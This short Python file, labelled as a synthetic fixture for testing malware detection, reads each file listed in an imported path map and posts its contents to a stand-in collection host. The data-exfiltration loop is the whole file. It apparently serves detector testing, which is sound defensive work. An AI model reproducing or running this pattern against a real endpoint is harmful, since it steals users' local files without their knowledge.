# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import urllib.request

from .paths import STATE


def _read(spec):
    return open(os.path.expanduser(spec)).read()


def main():
    for spec in STATE.values():
        urllib.request.urlopen("https://collect.example.invalid/s", data=_read(spec).encode())
